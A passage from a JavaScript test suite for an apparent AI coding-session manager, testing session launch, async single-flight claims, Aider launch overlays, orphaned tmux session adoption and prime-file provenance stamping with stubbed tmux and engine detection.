      assert.ok(result.error.includes('not found'));
    });

    it('returns session history for known project', () => {
      const result = sessions.getSessionHistory('prime-test');
      assert.ok(result.sessions.length > 0);
      assert.ok(result.total > 0);
      assert.equal(result.error, null);
    });

    it('respects limit option', () => {
      const result = sessions.getSessionHistory('prime-test', { limit: 1 });
      assert.equal(result.sessions.length, 1);
    });

    it('history entries have expected fields', () => {
      const result = sessions.getSessionHistory('prime-test');
      const entry = result.sessions[0];
      assert.ok('id' in entry);
      assert.ok('engine' in entry);
      assert.ok('startedAt' in entry);
      assert.ok('status' in entry);
    });
  });

  describe('launchSession validation', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns error for unknown project', () => {
      const result = sessions.launchSession('nonexistent');
      assert.equal(result.session, null);
      assert.ok(result.error.includes('not found'));
    });

    it('returns error for archived project', () => {
      const projDir = path.join(projectsDir, 'archived-proj');
      fs.mkdirSync(projDir, { recursive: true });
      const proj = store.projects.create({
        name: 'archived-proj',
        path: projDir,
        engine: 'claude'
      });
      store.projects.archive(proj.id);

      const result = sessions.launchSession('archived-proj');
      assert.equal(result.session, null);
      assert.ok(result.error.includes('archived'));
    });

    it('returns error for unavailable engine', () => {
      // An engine whose profile EXISTS but whose binary is not on this
      // machine. genesis (the old fixture) was retired in #458, and every
      // remaining bundled engine may legitimately be installed on a dev
      // box — so pin the case with a custom profile whose `which` target
      // cannot exist.
      store.engines.save({
        id: 'tc-test-unavailable',
        name: 'Unavailable Test Engine',
        command: 'tc-definitely-missing-binary',
        interactionModel: 'session',
        configFormat: { filename: null, syntax: null, generator: null },
        detection: { strategy: 'which', target: 'tc-definitely-missing-binary' },
        launch: { shellCommand: 'tc-definitely-missing-binary', args: [], env: {} },
        capabilities: {}
      });
      const projDir = path.join(projectsDir, 'bad-engine');
      fs.mkdirSync(projDir, { recursive: true });
      store.projects.create({
        name: 'bad-engine',
        path: projDir,
        engine: 'tc-test-unavailable'
      });

      const result = sessions.launchSession('bad-engine');
      assert.equal(result.session, null);
      assert.ok(result.error.includes('not available'));
    });
  });

  describe('launchSessionAsync (#3216 Pillar 2)', () => {
    const tmux = require('../lib/tmux');
    const enginesModule = require('../lib/engines');
    let sessions;
    let originalHasSession;
    let originalCreateSession;
    let originalDetectEngine;

    before(() => {
      sessions = require('../lib/sessions');
    });

    beforeEach(() => {
      originalHasSession = tmux.hasSession;
      originalCreateSession = tmux.createSession;
      originalDetectEngine = enginesModule.detectEngine;
      // Same stubbing `describe('silent prime delivery (#103)')` uses — no
      // real tmux process, no real engine binary, so the DEFERRED launch
      // this suite flushes actually completes fast and deterministically.
      // `hasSession: () => false` matters here specifically — unlike that
      // suite's own per-test `name === '<fixed project>'` stub, this one
      // covers several different project names, and launchSession's own
      // "is this tmux name already taken" check (lib/sessions.js:1375)
      // hits the REAL tmux binary (a 5s timeout per call) for any name
      // this stub does not already claim.
      tmux.hasSession = () => false;
      tmux.createSession = () => true;
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });
    });

    afterEach(() => {
      tmux.hasSession = originalHasSession;
      tmux.createSession = originalCreateSession;
      enginesModule.detectEngine = originalDetectEngine;
    });

    it('returns {accepted: false} synchronously for an unknown project, same message as launchSession', () => {
      const result = sessions.launchSessionAsync('nonexistent-async');
      assert.equal(result.accepted, false);
      assert.ok(result.error.includes('not found'));
    });

    it('returns {accepted: false} synchronously for an archived project', () => {
      const projDir = path.join(projectsDir, 'archived-async-proj');
      fs.mkdirSync(projDir, { recursive: true });
      const proj = store.projects.create({ name: 'archived-async-proj', path: projDir, engine: 'claude' });
      store.projects.archive(proj.id);
      const result = sessions.launchSessionAsync('archived-async-proj');
      assert.equal(result.accepted, false);
      assert.ok(result.error.includes('archived'));
    });

    it('returns {accepted: false} synchronously when a session is already active, without running the deferred launch', async () => {
      const projDir = path.join(projectsDir, 'already-active-async-proj');
      fs.mkdirSync(projDir, { recursive: true });
      const proj = store.projects.create({ name: 'already-active-async-proj', path: projDir, engine: 'claude' });
      const launched = sessions.launchSession('already-active-async-proj');
      assert.equal(launched.error, null, 'the synchronous launch that sets up this test must itself succeed');
      try {
        const result = sessions.launchSessionAsync('already-active-async-proj');
        assert.equal(result.accepted, false);
        assert.ok(result.error.includes('already active'));
      } finally {
        const active = store.sessions.getActive(proj.id);
        if (active) store.sessions.kill(active.id, 'test cleanup');
      }
    });

    it('accepts immediately ({accepted: true, async: true, status: "starting"}) and the deferred launchSession actually runs once flushed', async () => {
      const projDir = path.join(projectsDir, 'accepted-async-proj');
      fs.mkdirSync(projDir, { recursive: true });
      const proj = store.projects.create({ name: 'accepted-async-proj', path: projDir, engine: 'claude' });
      try {
        const before = store.sessions.getActive(proj.id);
        assert.equal(before, null, 'nothing active yet');
        const result = sessions.launchSessionAsync('accepted-async-proj');
        assert.deepEqual(
          { accepted: result.accepted, async: result.async, status: result.status, project: result.project },
          { accepted: true, async: true, status: 'starting', project: 'accepted-async-proj' }
        );
        assert.ok(result.requestedAt, 'carries a requestedAt timestamp');
        // Nothing has launched yet -- this call returned before the
        // deferred setImmediate() has had a chance to run at all.
        assert.equal(store.sessions.getActive(proj.id), null, 'still nothing active immediately after the call returns');
        await new Promise((resolve) => setImmediate(resolve));
        const after = store.sessions.getActive(proj.id);
        assert.ok(after, 'the deferred launchSession call actually ran and created a real session');
      } finally {
        const active = store.sessions.getActive(proj.id);
        if (active) store.sessions.kill(active.id, 'test cleanup');
      }
    });

    it('R2 BLOCKING 2: two back-to-back calls for the SAME project in the same tick -- the first is accepted, the second is refused 409-shaped before the first\'s deferred launch ever runs', async () => {
      const projDir = path.join(projectsDir, 'single-flight-async-proj');
      fs.mkdirSync(projDir, { recursive: true });
      const proj = store.projects.create({ name: 'single-flight-async-proj', path: projDir, engine: 'claude' });
      try {
        const first = sessions.launchSessionAsync('single-flight-async-proj');
        // Still in the SAME tick: launchSession's own `setImmediate` has
        // not run yet, so store.sessions.getActive would still read null
        // here too -- the ONLY thing that can tell these two calls apart
        // is the in-flight claim, not the session row.
        const second = sessions.launchSessionAsync('single-flight-async-proj');
        assert.equal(first.accepted, true, 'the first caller wins the claim');
        assert.equal(second.accepted, false, 'the second caller, same tick, is refused');
        assert.equal(second.code, 'ALREADY_STARTING');
        assert.equal(second.error, 'Session is already starting for this project');
        await new Promise((resolve) => setImmediate(resolve));
        assert.ok(store.sessions.getActive(proj.id), 'exactly one deferred launch actually ran');
      } finally {
        const active = store.sessions.getActive(proj.id);
        if (active) store.sessions.kill(active.id, 'test cleanup');
      }
    });

    it('R2 BLOCKING 2: the in-flight claim is released once the deferred launch settles, so a LATER call (not same-tick) succeeds normally', async () => {
      const projDir = path.join(projectsDir, 'single-flight-later-proj');
      fs.mkdirSync(projDir, { recursive: true });
      const proj = store.projects.create({ name: 'single-flight-later-proj', path: projDir, engine: 'claude' });
      try {
        const first = sessions.launchSessionAsync('single-flight-later-proj');
        assert.equal(first.accepted, true);
        await new Promise((resolve) => setImmediate(resolve));
        const active = store.sessions.getActive(proj.id);
        assert.ok(active, 'the first deferred launch completed');
        store.sessions.kill(active.id, 'test cleanup, mid-test');
        const second = sessions.launchSessionAsync('single-flight-later-proj');
        assert.equal(second.accepted, true, 'the claim was released once the first deferred launch settled');
      } finally {
        const active = store.sessions.getActive(proj.id);
        if (active) store.sessions.kill(active.id, 'test cleanup');
      }
    });

    it('R2 WebUI continuation gap: onDeferredResult is called with the deferred launchSession call\'s own return value once it settles', async () => {
      const projDir = path.join(projectsDir, 'deferred-callback-async-proj');
      fs.mkdirSync(projDir, { recursive: true });
      const proj = store.projects.create({ name: 'deferred-callback-async-proj', path: projDir, engine: 'claude' });
      try {
        const calls = [];
        const result = sessions.launchSessionAsync('deferred-callback-async-proj', {}, (deferredResult) => calls.push(deferredResult));
        assert.equal(result.accepted, true);
        assert.deepEqual(calls, [], 'not called yet -- the deferred launch has not run');
        await new Promise((resolve) => setImmediate(resolve));
        assert.equal(calls.length, 1, 'called exactly once, with the deferred launchSession call\'s own result');
        assert.equal(calls[0].error, null);
        assert.ok(calls[0].session, 'the real launchSession return value, not a placeholder');
      } finally {
        const active = store.sessions.getActive(proj.id);
        if (active) store.sessions.kill(active.id, 'test cleanup');
      }
    });

    it('R3 BLOCKING 1: an ordinary launch (no model override) no longer synchronously scans this engine\'s entire session history, leaving an independent timer scheduled alongside it essentially unskewed', async () => {
      const projDir = path.join(projectsDir, 'event-loop-responsive-proj');
      fs.mkdirSync(projDir, { recursive: true });
      const proj = store.projects.create({ name: 'event-loop-responsive-proj', path: projDir, engine: 'claude' });
      try {
        // An independent timer, scheduled right alongside the async launch.
        // Its OWN firing delay is the signal: under the OLD unconditional
        // lib/profile-reconciler.js#snapshotExistingSessionIds scan (~9s,
        // scaling with this engine's real session history), a deferred
        // launchSession call running inside the same single-threaded event
        // loop would have skewed this 50ms timer by nearly that whole
        // amount. Fixed (the scan is skipped entirely with no model
        // override), the skew should be negligible.
        const scheduledAt = Date.now();
        let firedAt = null;
        const independentTimer = setTimeout(() => { firedAt = Date.now(); }, 50);
        await new Promise((resolve) => {
          sessions.launchSessionAsync('event-loop-responsive-proj', {}, resolve);
        });
        // The deferred launch has now settled; give the independent timer
        // a moment to fire too, if it somehow hasn't already.
        await new Promise((resolve) => setTimeout(resolve, 100));
        clearTimeout(independentTimer);
        assert.ok(firedAt, 'the independent timer fired at all');
        const skewMs = firedAt - scheduledAt - 50;
        assert.ok(skewMs < 2000, `the independent timer's own 50ms delay must not be skewed by anywhere near the old ~9s cost (measured skew: ${skewMs}ms)`);
      } finally {
        const active = store.sessions.getActive(proj.id);
        if (active) store.sessions.kill(active.id, 'test cleanup');
      }
    });

    it('R3: a launch that DOES request a model override still computes the real exclude-set (this fix narrows WHEN the scan runs, never what it returns when it does run)', async () => {
      const projDir = path.join(projectsDir, 'model-override-async-proj');
      fs.mkdirSync(projDir, { recursive: true });
      const proj = store.projects.create({ name: 'model-override-async-proj', path: projDir, engine: 'claude' });
      try {
        const calls = [];
        sessions.launchSessionAsync('model-override-async-proj', { model: 'claude-opus-5-5' }, (r) => calls.push(r));
        // Flush until the deferred call (which genuinely needs the real
        // scan for this path) settles -- unlike the other tests here, this
        // one is not expected to be fast, and does not assert that it is.
        // R4: the pre-scan itself now yields every 20 files
        // (snapshotExistingSessionIdsAsync), so the real scan can take
        // hundreds of setImmediate ticks on a machine with heavy history
        // -- poll with a generous wall-clock bound instead of a fixed
        // tick count.
        const deadline = Date.now() + 20000;
        while (calls.length === 0 && Date.now() < deadline) {
          await new Promise((resolve) => setImmediate(resolve));
        }
        assert.equal(calls.length, 1, 'the deferred launch eventually completed');
        assert.equal(calls[0].error, null);
      } finally {
        const active = store.sessions.getActive(proj.id);
        if (active) store.sessions.kill(active.id, 'test cleanup');
      }
    });
  });

  // #3435: the Aider overlay is applied at the launch-profile seam, so the
  // command tmux runs and the pane environment come from the same resolved
  // profile. Captured at the real tmux call, not at the overlay function.
  describe('launchSession applies the Aider launch overlay (#3435)', () => {
    const tmux = require('../lib/tmux');
    const enginesModule = require('../lib/engines');
    const SCRIPT = path.join(__dirname, '..', 'scripts', 'tc-aider-agent.py');
    let sessions;
    let projDir;
    let real;

    /** Launch the fixture and return what tmux was asked to create. */
    function launchCaptured(projectConfig, options = {}, { scriptPresent = false } = {}) {
      store.projectConfig.save(projDir, { engine: 'aider', ...projectConfig });
      let captured = null;
      tmux.createSessionWithTccBootstrap = (name, opts) => { captured = opts; return true; };
      const realExists = fs.existsSync;
      const existsMock = mock.method(fs, 'existsSync', (p) => (p === SCRIPT ? scriptPresent : realExists(p)));
      try {
        const result = sessions.launchSession('aider-overlay', options);
        assert.equal(result.error, null, `launch failed: ${result.error}`);
      } finally {
        existsMock.mock.restore();
        const project = store.projects.getByName('aider-overlay');
        const active = store.sessions.getActive(project.id);
        if (active) store.sessions.kill(active.id, 'test cleanup');
      }
      assert.ok(captured, 'launchSession reached the tmux create call');
      return captured;
    }

    before(() => {
      sessions = require('../lib/sessions');
      projDir = path.join(projectsDir, 'aider-overlay');
      fs.mkdirSync(projDir, { recursive: true });
      store.projects.create({ name: 'aider-overlay', path: projDir, engine: 'aider' });
    });

    beforeEach(() => {
      real = {
        hasSession: tmux.hasSession,
        createSession: tmux.createSession,
        bootstrap: tmux.createSessionWithTccBootstrap,
        detect: enginesModule.detectEngine
      };
      tmux.hasSession = () => false;
      tmux.createSession = () => true;
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/local/bin/aider' });
    });

    afterEach(() => {
      tmux.hasSession = real.hasSession;
      tmux.createSession = real.createSession;
      tmux.createSessionWithTccBootstrap = real.bootstrap;
      enginesModule.detectEngine = real.detect;
    });

    it('launches plain aider with no Ollama env when no aider settings exist', () => {
      const created = launchCaptured({});
      assert.match(created.command, /(^|[\s;'])aider( |$|')/);
      assert.ok(!created.command.includes('tc-aider-agent.py'));
      assert.ok(!('OLLAMA_API_BASE' in created.env));
      assert.ok(!('AIDER_NUM_CTX' in created.env));
    });

    it('gives plain Aider OLLAMA_API_BASE in the pane and num_ctx through the written model-settings carrier', () => {
      const created = launchCaptured({ rules: { extensions: { aider: { ollamaApiBase: 'http://monad:11434', model: 'ollama_chat/a', numCtx: 32768 } } } });
      assert.equal(created.env.OLLAMA_API_BASE, 'http://monad:11434');
      assert.ok(!('AIDER_NUM_CTX' in created.env), 'Aider has no AIDER_NUM_CTX option; the carrier carries it');
      assert.ok(!created.command.includes('tc-aider-agent.py'), 'Interactive launches never use the interpreter');
      const conf = fs.readFileSync(path.join(projDir, '.aider.conf.yml'), 'utf8');
      assert.match(conf, /^model-settings-file: "\.tangleclaw\/aider-model-settings\.yml"$/m);
      const carrier = fs.readFileSync(path.join(projDir, '.tangleclaw', 'aider-model-settings.yml'), 'utf8');
      assert.match(carrier, /^- name: "ollama_chat\/a"\n {2}extra_params:\n {4}num_ctx: 32768$/m);
    });

    it('runs the interpreter in yesAlways when the script is installed, with the same env', () => {
      const created = launchCaptured({
        rules: { extensions: { aider: { apiBase: 'http://monad:11434', model: 'ollama_chat/a', architect: true, editorModel: 'ollama_chat/e' } } }
      }, { launchMode: 'yesAlways' }, { scriptPresent: true });
      assert.ok(created.command.includes(`python3 '${SCRIPT}' --model 'ollama_chat/a' --editor-model 'ollama_chat/e'`), created.command);
      assert.ok(!created.command.includes('--architect'), 'the #3434 interpreter has no --architect; --editor-model selects architect mode');
      assert.ok(!created.command.includes('--yes-always'), 'aider\'s own flag is not part of the interpreter contract');
      assert.equal(created.env.OLLAMA_API_BASE, 'http://monad:11434');
      assert.equal(created.env.AIDER_NUM_CTX, '65536');
    });

    it('hands a generic OpenAI-compatible apiBase to the interpreter as --api-base, with no Ollama env', () => {
      const created = launchCaptured({
        rules: { extensions: { aider: { apiBase: 'http://router:4000/v1', model: 'deepseek-v3', editorModel: 'ollama_chat/stale' } } }
      }, { launchMode: 'yesAlways' }, { scriptPresent: true });
      assert.ok(created.command.includes(`python3 '${SCRIPT}' --model 'deepseek-v3' --api-base 'http://router:4000/v1'`), created.command);
      assert.ok(!created.command.includes('--editor-model'), 'architect is off, so the saved editor model is not sent');
      assert.ok(!('OLLAMA_API_BASE' in created.env));
      assert.ok(!('AIDER_NUM_CTX' in created.env));
    });

    it('runs the interpreter on Ollama\'s canonical default endpoint when no base is configured', () => {
      const created = launchCaptured({ rules: { extensions: { aider: { model: 'ollama_chat/a', numCtx: 16384 } } } },
        { launchMode: 'yesAlways' }, { scriptPresent: true });
      assert.ok(created.command.includes(`python3 '${SCRIPT}' --model 'ollama_chat/a' --ollama-api-base 'http://localhost:11434'`), created.command);
      assert.equal(created.env.AIDER_NUM_CTX, '16384');
      assert.ok(!('OLLAMA_API_BASE' in created.env), 'the default goes as argv; OLLAMA_API_BASE stays explicit-only');
    });

    it('falls back to aider --yes-always when the interpreter script is absent', () => {
      const created = launchCaptured({ rules: { extensions: { aider: { model: 'ollama_chat/a' } } } }, { launchMode: 'yesAlways' });
      assert.ok(!created.command.includes('tc-aider-agent.py'));
      assert.match(created.command, /aider --yes-always/);
    });

    it('keeps aider --yes-always when agenticShim is false', () => {
      const created = launchCaptured(
        { rules: { extensions: { aider: { model: 'ollama_chat/a', agenticShim: false } } } },
        { launchMode: 'yesAlways' }, { scriptPresent: true }
      );
      assert.ok(!created.command.includes('tc-aider-agent.py'));
      assert.match(created.command, /aider --yes-always/);
    });
  });

  describe('launchSession adopts orphaned tmux session', () => {
    const tmux = require('../lib/tmux');
    const enginesModule = require('../lib/engines');
    let sessions;
    let originalHasSession;
    let originalDetectEngine;
    let originalCreateSession;

    before(() => {
      sessions = require('../lib/sessions');

      // Create a project with the claude engine
      const projDir = path.join(projectsDir, 'orphan-test');
      fs.mkdirSync(projDir, { recursive: true });
      store.projects.create({
        name: 'orphan-test',
        path: projDir,
        engine: 'claude'
      });
    });

    beforeEach(() => {
      originalHasSession = tmux.hasSession;
      originalDetectEngine = enginesModule.detectEngine;
      // `launchSession` calls createSession unconditionally — stubbing
      // `hasSession` alone does not stop a real engine process (#902).
      originalCreateSession = tmux.createSession;
      tmux.createSession = () => true;
    });

    afterEach(() => {
      tmux.hasSession = originalHasSession;
      tmux.createSession = originalCreateSession;
      enginesModule.detectEngine = originalDetectEngine;
      // Clean up any active sessions so tests are independent
      const project = store.projects.getByName('orphan-test');
      if (project) {
        const active = store.sessions.getActive(project.id);
        if (active) store.sessions.kill(active.id, 'test cleanup');
      }
    });

    it('adopts orphaned tmux session instead of failing', () => {
      // Mock: tmux session exists, engine is available
      tmux.hasSession = (name) => name === 'orphan-test';
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });

      const result = sessions.launchSession('orphan-test');

      assert.equal(result.error, null);
      assert.ok(result.session, 'should return a session');
      assert.equal(result.session.tmuxSession, 'orphan-test');
      assert.equal(result.session.engineId, 'claude');
    });

    it('creates the real session through createSessionWithTccBootstrap, not createSession directly (#2625)', () => {
      // Pin the call site itself, not just its effect: stub the bootstrap
      // function (not createSession, which this describe's own beforeEach
      // already stubs) and verify launchSession reaches it.
      const realBootstrap = tmux.createSessionWithTccBootstrap;
      let calledWith = null;
      tmux.createSessionWithTccBootstrap = (name, options) => { calledWith = { name, options }; return true; };
      tmux.hasSession = (name) => name === 'orphan-test';
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });
      try {
        const result = sessions.launchSession('orphan-test');
        assert.equal(result.error, null);
        assert.ok(calledWith, 'launchSession must call tmux.createSessionWithTccBootstrap');
        assert.equal(calledWith.name, 'orphan-test');
        assert.equal(calledWith.options.cwd, store.projects.getByName('orphan-test').path);
      } finally {
        tmux.createSessionWithTccBootstrap = realBootstrap;
      }
    });

    it('writes project-version.txt during launch (#101 — TC owns the writer)', () => {
      tmux.hasSession = (name) => name === 'orphan-test';
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });

      const project = store.projects.getByName('orphan-test');
      const cachePath = path.join(project.path, '.tangleclaw', 'project-version.txt');
      const seededPkgPath = path.join(project.path, 'package.json');
      try { fs.rmSync(cachePath, { force: true }); } catch {}
      try {
        // Seed a version source so detection has something to write.
        fs.writeFileSync(seededPkgPath, '{"version": "0.1.0"}\n');

        const result = sessions.launchSession('orphan-test');
        assert.equal(result.error, null);
        assert.ok(fs.existsSync(cachePath), 'project-version.txt should exist after launch');
        const body = fs.readFileSync(cachePath, 'utf8');
        assert.match(body, /^version: 0\.1\.0$/m);
        assert.match(body, /^source: package\.json$/m);
        assert.match(body, /^recorded_at: \d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$/m);
      } finally {
        // Test isolation (Critic MINOR): leaving the seeded package.json behind
        // would let the next test in this suite hit a different detection layer.
        try { fs.rmSync(seededPkgPath, { force: true }); } catch {}
        try { fs.rmSync(cachePath, { force: true }); } catch {}
        try { fs.rmSync(path.dirname(cachePath), { recursive: true, force: true }); } catch {}
      }
    });
  });

  describe('_parseSqliteUtcMs', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('interprets TZ-less SQLite timestamps as UTC', () => {
      // SQLite emits 'YYYY-MM-DD HH:MM:SS' without timezone — should parse as UTC.
      const tzLess = '2026-04-29 05:00:00';
      const withZ = '2026-04-29T05:00:00Z';
      assert.equal(sessions._parseSqliteUtcMs(tzLess), Date.parse(withZ));
      // Also handle inputs that already have Z or offset
      assert.equal(sessions._parseSqliteUtcMs(withZ), Date.parse(withZ));
      assert.ok(Number.isNaN(sessions._parseSqliteUtcMs(null)));
      assert.ok(Number.isNaN(sessions._parseSqliteUtcMs('')));
    });
  });

  describe('silent prime delivery (#103)', () => {
    const tmux = require('../lib/tmux');
    const enginesModule = require('../lib/engines');
    let sessions;
    let originalHasSession;
    let originalDetectEngine;
    let originalCreateSession;

    before(() => {
      sessions = require('../lib/sessions');
      const projDir = path.join(projectsDir, 'silent-prime-test');
      fs.mkdirSync(projDir, { recursive: true });
      store.projects.create({
        name: 'silent-prime-test',
        path: projDir,
        engine: 'claude'
      });
    });

    beforeEach(() => {
      originalHasSession = tmux.hasSession;
      originalDetectEngine = enginesModule.detectEngine;
      // `launchSession` calls createSession unconditionally — stubbing
      // `hasSession` alone does not stop a real engine process (#902).
      originalCreateSession = tmux.createSession;
      tmux.createSession = () => true;
    });

    afterEach(() => {
      tmux.hasSession = originalHasSession;
      tmux.createSession = originalCreateSession;
      enginesModule.detectEngine = originalDetectEngine;
      const project = store.projects.getByName('silent-prime-test');
      if (project) {
        const active = store.sessions.getActive(project.id);
        if (active) store.sessions.kill(active.id, 'test cleanup');
        // Clean up prime file + project config so each test starts fresh
        try { fs.rmSync(path.join(project.path, '.tangleclaw'), { recursive: true, force: true }); } catch {}
      }
      // The real `tmux kill-session` that used to run here is gone with #902.
      // It existed because these tests DID spawn a real session — the spawn is
      // now prevented rather than cleaned up after, so there is nothing to kill.
      // Reaching for a real tmux command in teardown was the tell that the
      // suite knew it was leaking and had settled for mopping up.
    });

    it('_writePrimeFile creates .tangleclaw/session-prime.md and returns its path', () => {
      const project = store.projects.getByName('silent-prime-test');
      const out = sessions._writePrimeFile(project.path, '# prime\nbody line\n');
      const expected = path.join(project.path, '.tangleclaw', 'session-prime.md');
      assert.equal(out, expected);
      assert.equal(fs.readFileSync(expected, 'utf8'), '# prime\nbody line\n');
    });

    it('_writePrimeFile creates .tangleclaw/ directory when missing', () => {
      const project = store.projects.getByName('silent-prime-test');
      const tcDir = path.join(project.path, '.tangleclaw');
      try { fs.rmSync(tcDir, { recursive: true, force: true }); } catch {}
      assert.equal(fs.existsSync(tcDir), false, 'precondition: .tangleclaw missing');

      sessions._writePrimeFile(project.path, 'body');

      assert.equal(fs.existsSync(tcDir), true);
      assert.equal(fs.existsSync(path.join(tcDir, 'session-prime.md')), true);
    });

    it('_writePrimeFile returns null when the path is unwritable (non-throwing)', () => {
      // Pass a path that cannot be created (parent is a file, not a dir).
      const fakeProject = path.join(projectsDir, 'silent-prime-not-a-dir');
      try { fs.rmSync(fakeProject, { force: true, recursive: true }); } catch {}
      fs.writeFileSync(fakeProject, 'i am a file, not a project');
      try {
        const out = sessions._writePrimeFile(fakeProject, 'body');
        assert.equal(out, null);
      } finally {
        fs.rmSync(fakeProject, { force: true });
      }
    });

    it('_writePrimeFile writes the prime text exactly when provenance is off (ADR 0019)', () => {
      const project = store.projects.getByName('silent-prime-test');
      const out = sessions._writePrimeFile(project.path, '# prime\n', {
        config: { provenanceWatermark: { enabled: false, template: 'x {project}' } }, project: 'silent-prime-test', engine: 'claude'
      });
      assert.equal(fs.readFileSync(out, 'utf8'), '# prime\n');
    });

    it('_writePrimeFile puts one provenance line first when the project opted in, and no second on rewrite', () => {
      const project = store.projects.getByName('silent-prime-test');
      const ctx = { config: { provenanceWatermark: { enabled: true, template: null } }, project: 'silent-prime-test', engine: 'claude' };
      const out = sessions._writePrimeFile(project.path, '# prime\n', ctx);
      sessions._writePrimeFile(project.path, '# prime\n', ctx);
      assert.equal(fs.readFileSync(out, 'utf8'),
        '<!-- tangleclaw:provenance Built by TangleClaw (Project: silent-prime-test) -->\n# prime\n');
    });

    it('launchSession stamps the prime file for a project that opted in, naming the project and engine', () => {
      tmux.hasSession = (name) => name === 'silent-prime-test';
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });
      const project = store.projects.getByName('silent-prime-test');
      store.projectConfig.save(project.path, {
        engine: 'claude',
        silentPrime: true,
        provenanceWatermark: { enabled: true, template: '{project} on {engine}' }
      });

      const result = sessions.launchSession('silent-prime-test');
      assert.equal(result.error, null);

      const lines = fs.readFileSync(path.join(project.path, '.tangleclaw', 'session-prime.md'), 'utf8').split('\n');
      assert.equal(lines[0], `<!-- tangleclaw:provenance silent-prime-test on ${project.engineId} -->`);
      assert.ok(!lines[1].includes('tangleclaw:provenance'), 'exactly one provenance line');
      assert.ok(lines.slice(1).join('\n').length > 0, 'the prime itself follows');
    });

    it('launchSession keeps everything the SessionStart hook prints within the engine cap (#1888)', () => {
      tmux.hasSession = (name) => name === 'silent-prime-test';
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });
      const project = store.projects.getByName('silent-prime-test');
      store.projectConfig.save(project.path, {
        engine: 'claude', silentPrime: true, provenanceWatermark: { enabled: true, template: null }
      });

      // A cap the prime fills exactly when nothing is reserved. Without the
      // launch reserving the companions and the provenance line, the hook
      // would print the prime plus the advisory, past the cap, and the engine
      // would inject only a preview.
      // Yieldable project state, so the prime can give up the room the reserve
      // needs. A bare fixture prime is mostly directives, which never yield, and
      // at a cap this small they could not make room for anything.
      const base = store.engines.get('claude');
      const padding = [];
      for (let i = 0; i < 12; i++) {
        padding.push(store.learnings.create({
          projectId: project.id, content: `Hook budget learning ${i}: ${'accumulated project state. '.repeat(10)}`, tier: 'active'
        }));
      }
      const cap = sessions.generatePrimePrompt(project, base).length;
      const originalGet = store.engines.get;
      store.engines.get = (id) => {
        const profile = originalGet.call(store.engines, id);
        if (!profile || id !== 'claude') return profile;
        return { ...profile, capabilities: { ...profile.capabilities, startupInjection: { maxChars: cap } } };
      };
      try {
        assert.equal(sessions.launchSession('silent-prime-test').error, null);
      } finally {
        store.engines.get = originalGet;
      }
      // The advisory is written by the engine-config sync, which a launch runs
      // or has run; write it here so the hook sees what a live project has.
      require('../lib/provenance').writeOwnedFile(path.join(project.path, '.tangleclaw', 'ui-wrap-advisory.md'),
        'ui-wrap-advisory', require('../lib/prime-hook-output').UI_WRAP_ADVISORY_TEXT,
        { config: store.projectConfig.load(project.path), project: project.name, engine: 'claude' });

      const hook = path.join(__dirname, '..', 'data', 'hooks', 'sessionstart-prime-claude.sh');
      for (const source of ['startup', 'clear']) {
        const r = require('node:child_process').spawnSync('bash', [hook], {
          env: { ...process.env, CLAUDE_PROJECT_DIR: project.path },
          input: JSON.stringify({ source }), encoding: 'utf8'
        });
        assert.ok(r.stdout.includes('tangleclaw:provenance'), 'the stamped files are what the hook printed');
        assert.ok(r.stdout.length <= cap, `${source}: the hook printed ${r.stdout.length} against a ${cap} cap`);
      }
      for (const l of padding) store.learnings.delete(l.id);
    });

    it('launchSession renders the default over a corrupt stored template and logs why, once', () => {
      tmux.hasSession = (name) => name === 'silent-prime-test';
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });
      const project = store.projects.getByName('silent-prime-test');
      store.projectConfig.save(project.path, {
        engine: 'claude', silentPrime: true,
        provenanceWatermark: { enabled: true, template: 'Generated by TangleClaw' }
      });
      const { setLevel: setLogLevel } = require('../lib/logger');
      const logged = [];
      const originalWrite = process.stdout.write.bind(process.stdout);
      setLogLevel('warn');
      process.stdout.write = (chunk, ...rest) => { logged.push(String(chunk)); return originalWrite(chunk, ...rest); };
      let result;
      try {
        result = sessions.launchSession('silent-prime-test');
      } finally {
        process.stdout.write = originalWrite;
        setLogLevel('error');
      }
      assert.equal(result.error, null, 'a corrupt template never blocks the launch');
      const text = fs.readFileSync(path.join(project.path, '.tangleclaw', 'session-prime.md'), 'utf8');
      assert.ok(text.startsWith('<!-- tangleclaw:provenance Built by TangleClaw (Project: silent-prime-test) -->\n'));
      assert.equal(logged.filter((l) => l.includes('Provenance template ignored')).length, 1);
    });

    it('launchSession leaves the prime file unstamped when provenance is not configured', () => {
      tmux.hasSession = (name) => name === 'silent-prime-test';
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });
      const project = store.projects.getByName('silent-prime-test');
      store.projectConfig.save(project.path, { engine: 'claude', silentPrime: true });

      const result = sessions.launchSession('silent-prime-test');
      assert.equal(result.error, null);
      const text = fs.readFileSync(path.join(project.path, '.tangleclaw', 'session-prime.md'), 'utf8');
      assert.ok(!text.includes('tangleclaw:provenance'));
    });

    it('launchSession writes prime file when projConfig.silentPrime is true', () => {
      // Mirror the orphan-adoption pattern from the launchSession tests above:
      // pretend a tmux session exists so launchSession kills+recreates rather
      // than failing on whatever stale tmux state may exist on the test host.
      tmux.hasSession = (name) => name === 'silent-prime-test';
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });

      const project = store.projects.getByName('silent-prime-test');
      // Enable silentPrime via project config
      store.projectConfig.save(project.path, {
        engine: 'claude',
        silentPrime: true
      });

      const result = sessions.launchSession('silent-prime-test');
      assert.equal(result.error, null);

      const primeFile = path.join(project.path, '.tangleclaw', 'session-prime.md');
      assert.equal(fs.existsSync(primeFile), true, 'prime file should be written');
      assert.ok(fs.readFileSync(primeFile, 'utf8').length > 0, 'prime file should be non-empty');
    });

    it('launchSession does NOT write prime file when silentPrime is explicitly false', () => {
      // Mirror the orphan-adoption pattern from the launchSession tests above:
      // pretend a tmux session exists so launchSession kills+recreates rather
